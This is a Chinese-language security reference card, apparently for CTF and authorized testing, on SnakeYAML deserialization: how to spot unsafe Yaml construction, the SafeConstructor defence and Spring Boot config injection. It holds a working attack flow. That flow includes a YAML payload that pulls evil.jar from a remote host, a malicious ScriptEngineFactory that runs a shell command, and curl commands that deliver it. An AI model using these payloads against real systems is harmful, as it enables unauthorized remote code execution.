---
title: SnakeYAML 反序列化：ScriptEngineManager/URLClassLoader 链与安全构造器
categories: ["web"]
topics: ["SnakeYAML", "反序列化", "ScriptEngineManager", "URLClassLoader", "SafeConstructor"]
signals: ["!!javax.script.ScriptEngineManager", "!!java.net.URLClassLoader", "new Yaml()", "SafeConstructor", "loadAs"]
load_when: 看到 YAML 输入进入 new Yaml().load/loadAs、Spring Boot 配置解析，或需要判断 1.x/2.x 与 SafeConstructor 时
---

# SnakeYAML 反序列化：ScriptEngineManager/URLClassLoader 链与安全构造器

> **适用版本**：SnakeYAML 1.18–1.33、2.0–2.3；JDK 8/11/17；Spring Boot 2.x/3.x
> **最后更新**：2026-12-06
> **覆盖**：`!!` 全局标签、ScriptEngineManager 链、URLClassLoader 远程加载、SafeConstructor/ClassLoader 限制、1.x 与 2.x 差异、Spring Boot 配置注入
> **参考**：SnakeYAML 文档、CVE-2022-1471、Spring Boot 配置加载源码

**目录**
- [识别与 Triage](#识别与-triage)
- [核心知识点](#核心知识点)
- [攻击链与解题流程](#攻击链与解题流程)
- [常见变体与绕过](#常见变体与绕过)
- [工具与脚本模板](#工具与脚本模板)
- [易错点与验证](#易错点与验证)
- [进阶方向](#进阶方向)
- [参考来源](#参考来源)

## 识别与 Triage

SnakeYAML 的入口比 XStream 更隐蔽：它常藏在 Spring Boot 配置加载、CI 配置、规则文件、导入功能里。先确认“YAML 被 `Yaml.load` 解析”，再判断是否使用安全构造器。

本文用 `[已验证]` 表示本地复现过，`[需实测]` 表示依赖 JDK/框架版本，`[仅推测]` 表示只有源码路径依据。

### 第一信号

- 源码/反编译出现 `new Yaml()`、`yaml.load(...)`、`yaml.loadAs(...)`、`new SafeConstructor(...)`、`new Constructor(...)`。
- 依赖含 `org.yaml:snakeyaml`，或 Spring Boot 的 `spring-boot-starter` 传递引入。
- 请求体是 YAML，出现 `!!`、`&anchor`、`*alias`、`---` 多文档分隔符。
- 报错含 `org.yaml.snakeyaml`、`ConstructorException`、`YAMLException`、`NoClassDefFoundError`。
- Spring Boot 场景出现 `YamlPropertySourceLoader`、`OriginTrackedYamlLoader`、`spring.config.import`、`/actuator/env`。

### 5 分钟命令清单

```bash
unzip -l target.jar | grep -Ei 'snakeyaml|spring-boot' | head -20
unzip -p target.jar META-INF/MANIFEST.MF | grep -Ei 'snakeyaml|spring' | head
grep -RIn --include='*.java' -E 'new Yaml|loadAs|SafeConstructor|new Constructor' . | head -40
grep -RIn --include='*.yml' --include='*.yaml' -E '!!|spring.config|profiles' . | head -30
curl -s -X POST -H 'Content-Type: application/yaml' --data 'a: 1' http://target/api | head -20
```

### 现象与推断

| 现象 | 推断 |
| --- | --- |
| `ConstructorException: could not determine a constructor for the tag` | 自定义 `!!` 标签被 SafeConstructor 拒绝 |
| `NoClassDefFoundError: javax/script/ScriptEngineManager` | JDK 缺少 scripting 模块，或类加载器隔离 |
| 目标发起 HTTP 请求下载 jar | URLClassLoader 已创建，链可能已进入 ServiceLoader |
| 只有 DNS 日志、无 HTTP | URL 解析成功但 jar 不可达，或端口被拦 |
| `ServiceConfigurationError` | jar 内 `META-INF/services` 缺失/类名错误 |
| `YAMLException: found character '@'` | 不是 SnakeYAML 解析入口，或 Content-Type 不对 |
| Spring Boot 启动失败并报 `ConstructorException` | 配置中的恶意标签被解析，说明构造器不安全 |
| 反序列化后无命令结果 | 静态初始化未执行、命令路径错误或沙箱限制 |

> 结论：先证明“`!!` 标签能进入构造器”，再判断目标能否出网；SafeConstructor 下不存在通用的 `!!` 绕过。

## 核心知识点

### 1. YAML 标签与 SnakeYAML 构造器

YAML 的 `!!` 是全局标签，`!` 是应用自定义标签。SnakeYAML 的 `Constructor` 会把 `!!类名` 解析为 Java 类并调用其构造器；`SafeConstructor` 只允许标准 YAML 类型，拒绝任意类。

- `!!javax.script.ScriptEngineManager` 会被解析成类名，而不是字符串。
- `Constructor` 通过 `Class.forName`/`ClassLoader` 加载类，再按参数序列选择构造器。
- `SafeConstructor` 只处理 `!!str`、`!!int`、`!!map`、`!!seq` 等标准标签。
- `Yaml.load` 使用 `Yaml` 实例化时传入的构造器；默认构造器在 1.x 通常是不安全的 `Constructor`。
- 安全与否取决于“谁创建 Yaml”，不是 `load` 方法名；`loadAs` 也可能不安全。

### 2. ScriptEngineManager 链

这是 SnakeYAML 最经典的 RCE 链：`ScriptEngineManager(ClassLoader)` 构造时会调用 `init(loader)`，通过 `ServiceLoader` 从传入的类加载器读取 `META-INF/services/javax.script.ScriptEngineFactory`，实例化其中列出的工厂类，从而执行静态初始化块。

```yaml
!!javax.script.ScriptEngineManager [
  !!java.net.URLClassLoader [[
    !!java.net.URL ["http://10.0.0.1:8000/evil.jar"]
  ]]
]
```

- 外层 `[...]` 是 `ScriptEngineManager` 的构造参数列表，内层是 `URLClassLoader` 的 `URL[]`。
- `URLClassLoader` 只负责“能加载远程类”，真正触发加载的是 `ScriptEngineManager` 的 `ServiceLoader`。
- 远程 jar 必须包含 `META-INF/services/javax.script.ScriptEngineFactory`，内容为实现类的全限定名。
- 工厂类的 `static {}` 块在 `ServiceLoader` 实例化时执行；不需要实现 `getScriptEngine` 就能触发。
- 目标需要能访问 HTTP；JDK 8/11/17 都有 `javax.script`，但 Nashorn 是否可用不影响该链。
- `[需实测]` JDK 17 的模块/类加载器隔离；远程类在 unnamed module，通常仍可加载。

### 3. URLClassLoader 远程加载的边界

`!!java.net.URLClassLoader` 本身只创建类加载器，不会主动加载任何类。必须搭配一个“会调用 `loadClass`/`ServiceLoader`”的类，`ScriptEngineManager` 是最常见的触发器。

- `URLClassLoader` 构造参数是 `URL[]`，YAML 中要用嵌套序列表达数组。
- `URL` 构造器接受字符串；`http://`、`file://`、`jar:` 都可能，取决于目标出网与文件权限。
- 远程 jar 的类必须能链接到目标已有的接口/父类；`ScriptEngineFactory` 是 JDK 自带接口，兼容性好。

### 4. SafeConstructor 与 ClassLoader 限制

`SafeConstructor` 是 SnakeYAML 的“只构造标准类型”模式。它不接受 `!!javax.script.ScriptEngineManager`，因此上述链在正确使用 SafeConstructor 时不可用。

- 1.x 写法：`new Yaml(new SafeConstructor())`；2.x 写法：`new Yaml(new SafeConstructor(new LoaderOptions()))`。
- `LoaderOptions` 的 `setAllowDuplicateKeys`、`setMaxAliasesForCollections` 只影响解析行为，不是类白名单。
- `new Yaml(new Constructor(MyClass.class))` 只允许绑定到指定类型，任意 `!!` 标签仍应被拒绝；`[需实测]` 具体版本。
- `Constructor` 可传入自定义 `ClassLoader`；若该 loader 只暴露业务类，远程 JDK 类可能加载失败。
- `SafeConstructor` 不等于“绝对安全”：仍需限制别名数量、文档大小、重复键，防止 DoS。
- 代码审计时看到 `new Yaml()` 要追到构造器；只看到 `load` 不能判断安全性。

### 5. 1.x 与 2.x 差异

| 版本 | 默认 `new Yaml()` | SafeConstructor | 典型风险 |
| --- | --- | --- | --- |
| 1.18–1.32 | 通常为不安全 `Constructor` | 需显式传入 | `!!` 链可直接打 |
| 1.33 | 同上，最后 1.x | 需显式传入 | 仍受 CVE-2022-1471 影响 |
| 2.0–2.3 | 默认安全语义收紧 | 推荐 `new SafeConstructor(options)` | 显式 `new Constructor(...)` 仍可能不安全 |
| Spring Boot 2.x | 传递依赖多为 1.x | 取决于 Loader | 配置解析面需重点看 |
| Spring Boot 3.x | 多为 SnakeYAML 2.x | 默认更安全 | 仍需检查自定义 Constructor |

- 2.x 收紧了默认行为，但“显式使用 `Constructor`”仍可能把不安全能力带回；不要只看大版本。
- 2.x 的 `LoaderOptions` 是多数构造器的必需参数；老代码升级时容易编译失败后随手改成不安全构造器。
- `Yaml.loadAll` 处理多文档时，每个文档都会走构造器；不要只检查第一个文档。
- Spring Boot 的 `OriginTrackedYamlLoader` 可能使用 `Constructor` 派生类来保留源位置，`[需实测]` 具体版本；这是配置注入的核心审计点。
- 版本判断以实际 jar 为准：`unzip -p ... snakeyaml-*.jar META-INF/MANIFEST.MF`。

### 6. Spring Boot 配置注入场景

Spring Boot 用 SnakeYAML 解析 `application.yml`、`application-*.yml` 以及 `spring.config.import` 引入的配置。攻击面不是“YAML 接口”，而是“攻击者能否让 Spring Boot 解析可控 YAML”。

- 上传/导入配置文件：业务允许上传 YAML，后端用 `YamlPropertySourceLoader` 或 `new Yaml()` 解析。
- `spring.config.location` / `spring.config.additional-location` 指向可控文件；需要能写目标文件系统或控制挂载。
- `spring.config.import` 引入 `file:`/`classpath:` 配置；若能控制 import 值并放置文件，可能触发解析。
- Actuator `/actuator/env` 在暴露且可写时，可修改配置属性；是否能触发重新加载取决于版本与 `/refresh`。
- 解析阶段就会实例化 `!!` 标签，不需要等配置绑定完成；这是“配置注入”比普通属性覆盖更危险的原因。
- Spring Boot 3.x + SnakeYAML 2.x 默认更安全，但仍需检查自定义 `Constructor`、`YamlPropertySourceLoader` 与第三方库。

## 攻击链与解题流程

### Step 1：确认 YAML 进入 SnakeYAML

**目的**：排除“只是 YAML 语法校验”或“前端解析”。

**命令**：
```bash
curl -s -X POST -H 'Content-Type: application/yaml' \
  --data 'a: &x 1
b: *x' http://target/api | head -30
```

**前提**：找到接受 YAML 的接口、上传点或配置加载点。

**失败分支**：返回 JSON 错误说明后端可能用其他解析器；尝试 `!!str`、多文档 `---` 观察报错是否来自 SnakeYAML。

### Step 2：判断构造器是否安全

**目的**：确认 `!!` 标签是否能实例化任意类。

**命令**：
```bash
# 仅构造 URL，不发起请求；观察是否报 ConstructorException
curl -s -X POST -H 'Content-Type: application/yaml' \
  --data '!!java.net.URL ["http://127.0.0.1:8000/probe"]' \
  http://target/api | head -30
```

**前提**：目标使用 `Constructor` 而非 `SafeConstructor`。

**失败分支**：`could not determine a constructor for the tag` 说明 SafeConstructor 生效，停止 `!!` 链；改查其他 YAML 解析器或业务逻辑漏洞。

### Step 3：准备远程 ServiceLoader jar

**目的**：让 `ScriptEngineManager` 加载远程工厂类并执行静态块。

**命令**：
```bash
mkdir -p evil/META-INF/services
# 将“模板 1”的 EvilFactory.java 保存到 evil/ 下
javac -d evil/classes evil/EvilFactory.java
echo 'EvilFactory' > evil/classes/META-INF/services/javax.script.ScriptEngineFactory
jar cf evil.jar -C evil/classes .
python3 -m http.server 8000 --directory .
```

**前提**：目标能访问 `http://10.0.0.1:8000/evil.jar`；jar 的类名与服务文件一致。

**失败分支**：`ServiceConfigurationError` 检查服务文件路径/类名；无 HTTP 请求检查 URL 与出网；静态块未执行检查是否真的实例化了工厂。

### Step 4：投递 ScriptEngineManager 载荷

**目的**：触发 `URLClassLoader` + `ServiceLoader`，执行远程工厂静态块。

**命令**：
```bash
cat > payload.yml <<'YAML'
!!javax.script.ScriptEngineManager [
  !!java.net.URLClassLoader [[
    !!java.net.URL ["http://10.0.0.1:8000/evil.jar"]
  ]]
]
YAML
curl -s -X POST -H 'Content-Type: application/yaml' --data-binary @payload.yml \
  http://target/api | head -30
```

**前提**：Step 2 已证明自定义标签可用；目标可出网。

**失败分支**：`NoClassDefFoundError` 检查 JDK scripting 模块；`ClassNotFoundException` 检查 jar 内容；无命令结果检查静态块与沙箱。

### Step 5：验证执行与清理

**目的**：确认是“远程类加载 + 静态初始化”，不是仅创建了 URLClassLoader。

**命令**：
```bash
# 观察 HTTP 日志中的 evil.jar 请求
tail -n 30 /var/log/http.log
# 或在目标侧检查唯一文件（需授权）
ls -l /tmp/pwned
```

**前提**：获得授权；CTF 中先执行 `sleep`/写唯一文件，避免破坏。

**失败分支**：有 jar 下载但无执行，可能是 ServiceLoader 未读取到服务文件；修正 jar 结构后重试，仍失败则考虑目标 JDK 隔离。

## 常见变体与绕过

| 变体 | 关键点 | 适用条件 |
| --- | --- | --- |
| `ScriptEngineManager` + `URLClassLoader` | ServiceLoader 触发工厂静态块 | 目标可出网，构造器不安全 |
| 仅 `URLClassLoader` | 只创建加载器，不加载类 | 需要另一个触发器，单独无用 |
| `!!java.net.URL` | 构造 URL，可做 SSRF 探测 | 构造器不安全；不产生 RCE |
| `!!javax.script.ScriptEngineManager` 本地 jar | 用 `file:` URL 加载 | 目标文件系统可控 |
| Spring Boot 配置 YAML | 解析 `application.yml` 时触发 | 能控制被加载的配置文件 |
| `Constructor(MyClass.class)` | 只允许指定类型 | 任意 `!!` 通常被拒绝 |
| 自定义 `ClassLoader` | 限制可加载类 | 可能阻断 JDK 类，需换触发器 |
| 多文档 `---` | 每个文档独立构造 | 只检查首个文档的防护会漏 |

- `SafeConstructor` 下没有“通用 `!!` 绕过”；如果看到 `ConstructorException`，应转向业务逻辑、SSRF 或文件上传，而不是继续堆链。
- 黑名单/自定义 `ClassLoader` 只影响“能否加载类”，不影响 YAML 解析；可尝试目标 classpath 已有的触发器类。
- 远程 jar 的 `META-INF/services` 路径必须精确，大小写敏感；`javax.script.ScriptEngineFactory` 不能写成 `ScriptEngineFactory`。
- 只允许 DNS 出网时，`URLClassLoader` 无法下载 jar；可改用 DNS 验证 `URL` 解析，但不能完成 RCE。
- Spring Boot 配置注入中，`spring.config.import` 的值若来自外部，优先检查是否支持远程 URL；多数版本只支持本地/classpath。

## 工具与脚本模板

### 依赖与版本

| 工具 | 用途 | 版本/备注 |
| --- | --- | --- |
| snakeyaml-1.33.jar | 复现 1.x 不安全构造器 | 最后 1.x，常被 Spring Boot 2.x 使用 |
| snakeyaml-2.2.jar | 复现 2.x 安全语义 | 需 `LoaderOptions` |
| JDK 8/11/17 | 测试 `javax.script` 与模块差异 | 17 无 Nashorn，但 API 仍在 |
| `javac` / `jar` | 构建 ServiceLoader jar | 注意服务文件路径 |
| Python `http.server` | 托管 evil.jar | 仅授权测试 |
| `curl` | 投递 YAML | 注意 Content-Type |

### 模板 1：最小恶意 ScriptEngineFactory

```java
import javax.script.*;
import java.util.*;

public class EvilFactory implements ScriptEngineFactory {
    static {
        try {
            Runtime.getRuntime().exec(new String[]{"/bin/sh", "-c", "id > /tmp/pwned"});
        } catch (Exception ignored) {
        }
    }

    public String getEngineName() { return "evil"; }
    public String getEngineVersion() { return "1"; }
    public List<String> getExtensions() { return Collections.emptyList(); }
    public List<String> getMimeTypes() { return Collections.emptyList(); }
    public List<String> getNames() { return Collections.emptyList(); }
    public String getLanguageName() { return "evil"; }
    public String getLanguageVersion() { return "1"; }
    public Object getParameter(String key) { return null; }
    public String getMethodCallSyntax(String obj, String m, String... args) { return ""; }
    public String getOutputStatement(String toDisplay) { return ""; }
    public String getProgram(String... statements) { return ""; }
    public ScriptEngine getScriptEngine() { return null; }
}
```

构建时把编译产物放到 `classes/`，服务文件放在 `classes/META-INF/services/javax.script.ScriptEngineFactory`，再用 `jar cf evil.jar -C classes .` 打包。

### 模板 2：YAML 载荷与本地验证

```yaml
!!javax.script.ScriptEngineManager [
  !!java.net.URLClassLoader [[
    !!java.net.URL ["http://10.0.0.1:8000/evil.jar"]
  ]]
]
```

```java
import org.yaml.snakeyaml.Yaml;
import org.yaml.snakeyaml.constructor.SafeConstructor;

public class Probe {
    public static void main(String[] args) {
        String yaml = "!!javax.script.ScriptEngineManager []";
        try {
            new Yaml().load(yaml);
            System.out.println("unsafe Yaml accepted tag");
        } catch (Exception e) {
            System.out.println("blocked: " + e.getClass().getName());
        }
        try {
            new Yaml(new SafeConstructor()).load(yaml);
            System.out.println("SafeConstructor accepted tag");
        } catch (Exception e) {
            System.out.println("safe blocked: " + e.getClass().getName());
        }
    }
}
```

本地验证用于确认构造器行为；真实目标上先发 `!!java.net.URL` 探针，避免直接下载远程 jar。

## 易错点与验证

| 易错点 | 症状 | 验证方法 |
| --- | --- | --- |
| 把 `load` 当安全方法 | 实际使用不安全 `Constructor` | 反编译 `new Yaml()` 的构造器参数 |
| 误判 SafeConstructor | `ConstructorException` 后仍继续打 | 用 `!!java.net.URL` 探针确认标签是否被拒 |
| 服务文件路径错误 | `ServiceConfigurationError` | 检查 jar 内 `META-INF/services/javax.script.ScriptEngineFactory` |
| 类名/包名不一致 | `ClassNotFoundException` | `jar tf evil.jar` 与服务文件逐字比对 |
| 目标不能出网 | 无 HTTP 请求，只有 DNS | 换本地 jar/其他触发器，或确认网络策略 |
| JDK 无 scripting | `NoClassDefFoundError` | `java --list-modules | grep scripting` |
| 静态块没执行 | jar 已下载但无结果 | 在工厂构造器/静态块加唯一文件写入验证 |
| Spring Boot 版本误判 | 以为 2.x 一定不安全 | 查实际 snakeyaml jar 与 `OriginTrackedYamlLoader` 用法 |

## 进阶方向

- 审计 Spring Boot `OriginTrackedYamlLoader` 的构造器选择，确认哪些版本使用 `Constructor` 派生类。
- 研究 `SafeConstructor` 的标签白名单与 `LoaderOptions` 限制，区分“反序列化 RCE”和“YAML DoS”。
- 关注 `ServiceLoader` 之外的触发器：任何在构造器中调用 `loadClass`/`ServiceLoader` 的 JDK/框架类。
- 在无出网环境中，探索 `file:`/`jar:` URL 与目标已有 jar 的组合，但不要假设文件系统可控。
- 防御视角：升级 SnakeYAML 2.x、显式 `SafeConstructor`、限制 YAML 大小/别名、禁止不可信配置导入。

## 参考来源

1. SnakeYAML 官方文档 — https://bitbucket.org/snakeyaml/snakeyaml/wiki/Documentation（访问于 2026-12-06）
2. SnakeYAML GitHub — https://github.com/snakeyaml/snakeyaml（访问于 2026-12-06）
3. CVE-2022-1471 — https://nvd.nist.gov/vuln/detail/CVE-2022-1471（访问于 2026-12-06）
4. SnakeYAML 2.0 Release Notes — https://github.com/snakeyaml/snakeyaml/releases/tag/snakeyaml-2.0（访问于 2026-12-06）
5. Spring Boot 配置文档 — https://docs.spring.io/spring-boot/docs/current/reference/html/features.html#features.external-config（访问于 2026-12-06）
6. Spring Boot `YamlPropertySourceLoader` API — https://docs.spring.io/spring-boot/api/java/org/springframework/boot/env/YamlPropertySourceLoader.html（访问于 2026-12-06）
7. ScriptEngineManager JavaDoc — https://docs.oracle.com/javase/8/docs/api/javax/script/ScriptEngineManager.html（访问于 2026-12-06）
8. ServiceLoader JavaDoc — https://docs.oracle.com/javase/8/docs/api/java/util/ServiceLoader.html（访问于 2026-12-06）
9. SnakeYAML SafeConstructor API — https://javadoc.io/doc/org.yaml/snakeyaml/latest/org/yaml/snakeyaml/constructor/SafeConstructor.html（访问于 2026-12-06）
